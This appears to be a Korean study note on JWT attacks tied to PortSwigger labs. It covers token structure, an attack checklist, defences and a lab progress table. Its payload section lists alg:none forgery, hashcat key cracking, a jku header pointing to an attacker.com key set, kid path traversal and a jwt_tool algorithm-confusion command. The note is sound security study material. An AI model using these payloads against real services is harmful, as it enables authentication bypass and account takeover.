# JWT 공격

- 원문 주제: JWT
- 공식 랩 목록: [LABS.md](../../LABS.md#jwt)

> 강의 내용을 옮기지 말고, 이해한 내용을 내 말로 정리하세요.
>
> 아래 내용은 직접 정리한 초안입니다. 랩을 풀면서 고치고 덧붙이세요.

## 핵심 개념

JWT는 `헤더.페이로드.서명` 구조의 토큰이다. **서명 검증이 부실**하면 공격자가 페이로드(예: `"user":"administrator"`)를 바꿔 위조한다.

흔한 결함: 서명 미검증, `alg:none` 허용, 약한 비밀키(무차별 대입), `jwk`/`jku`/`kid` 헤더 주입, RS256↔HS256 알고리즘 혼동.

## 공격 흐름 / 체크리스트

1. 토큰을 디코드해 페이로드·`alg`·`kid` 등을 본다.
2. 서명을 지우거나 페이로드만 바꿔도 통과되는지(미검증).
3. `alg`를 `none`으로 바꿔 본다.
4. HS256이면 약한 키를 무차별 대입(`hashcat`, `jwt_tool`)한다.
5. `jwk`/`jku`/`kid` 헤더로 공격자 키를 주입하거나 경로 순회를 시도한다.
6. RS256 서비스에 HS256으로 서명해(공개키를 HMAC 키로) 알고리즘 혼동을 노린다.

## 자주 쓰는 페이로드

```text
# alg:none (서명 제거)
{"alg":"none","typ":"JWT"}  .  {"user":"administrator"}  .  (빈 서명)

# 약한 키 크래킹
hashcat -a 0 -m 16500 token.jwt wordlist.txt

# jku 헤더 주입 (공격자 JWK 세트 호스팅)
{"alg":"RS256","jku":"https://attacker.com/jwks.json","kid":"..."}

# kid 경로 순회 (예측 가능한 키 파일로)
{"alg":"HS256","kid":"../../dev/null"}   (빈 키로 서명)

# 알고리즘 혼동 (공개키를 HMAC 비밀로)
jwt_tool token -X k -pk public.pem
```

## 방어 방법

- 서버가 **서명을 항상 검증**하고, 허용 알고리즘을 고정한다(`none` 거부).
- 강력한 비밀키를 쓴다(HS256).
- `jku`/`jwk`/`kid`로 들어오는 키를 신뢰하지 않거나 허용 출처로 제한한다.
- `kid`를 파일 경로·쿼리에 그대로 쓰지 않는다.

## 랩 풀이

풀이 노트는 이 폴더에 [템플릿](../_TEMPLATE.md)을 복사해서 만들고, 아래 '노트' 칸에 링크하세요.

| 상태 | 난이도 | 랩 | 노트 |
|:---:|---|---|---|
| ⬜ | 🟢 초급 | [서명을 검증하지 않는 JWT 인증 우회](https://portswigger.net/web-security/jwt/lab-jwt-authentication-bypass-via-unverified-signature) |[풀이](01-jwt-authentication-bypass-via-unverified-signature.md) |
| ⬜ | 🟢 초급 | [결함 있는 서명 검증을 이용한 JWT 인증 우회](https://portswigger.net/web-security/jwt/lab-jwt-authentication-bypass-via-flawed-signature-verification) |[풀이](02-jwt-authentication-bypass-via-flawed-signature-verification.md) |
| ⬜ | 🟡 중급 | [약한 서명 키를 이용한 JWT 인증 우회](https://portswigger.net/web-security/jwt/lab-jwt-authentication-bypass-via-weak-signing-key) |[풀이](03-jwt-authentication-bypass-via-weak-signing-key.md) |
| ⬜ | 🟡 중급 | [jwk 헤더 인젝션을 이용한 JWT 인증 우회](https://portswigger.net/web-security/jwt/lab-jwt-authentication-bypass-via-jwk-header-injection) |[풀이](04-jwt-authentication-bypass-via-jwk-header-injection.md) |
| ⬜ | 🟡 중급 | [jku 헤더 인젝션을 이용한 JWT 인증 우회](https://portswigger.net/web-security/jwt/lab-jwt-authentication-bypass-via-jku-header-injection) |[풀이](05-jwt-authentication-bypass-via-jku-header-injection.md) |
| ⬜ | 🟡 중급 | [kid 헤더 경로 순회를 이용한 JWT 인증 우회](https://portswigger.net/web-security/jwt/lab-jwt-authentication-bypass-via-kid-header-path-traversal) |[풀이](06-jwt-authentication-bypass-via-kid-header-path-traversal.md) |
| ⬜ | 🔴 고급 | [알고리즘 혼동을 이용한 JWT 인증 우회](https://portswigger.net/web-security/jwt/algorithm-confusion/lab-jwt-authentication-bypass-via-algorithm-confusion) |[풀이](07-jwt-authentication-bypass-via-algorithm-confusion.md) |
| ⬜ | 🔴 고급 | [노출된 키 없이 알고리즘 혼동을 이용한 JWT 인증 우회](https://portswigger.net/web-security/jwt/algorithm-confusion/lab-jwt-authentication-bypass-via-algorithm-confusion-with-no-exposed-key) |[풀이](08-jwt-authentication-bypass-via-algorithm-confusion-with-no-ex.md) |

## 참고

- [PortSwigger — JWT attacks](https://portswigger.net/web-security/jwt)
- [OWASP — JWT Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/JSON_Web_Token_for_Java_Cheat_Sheet.html)
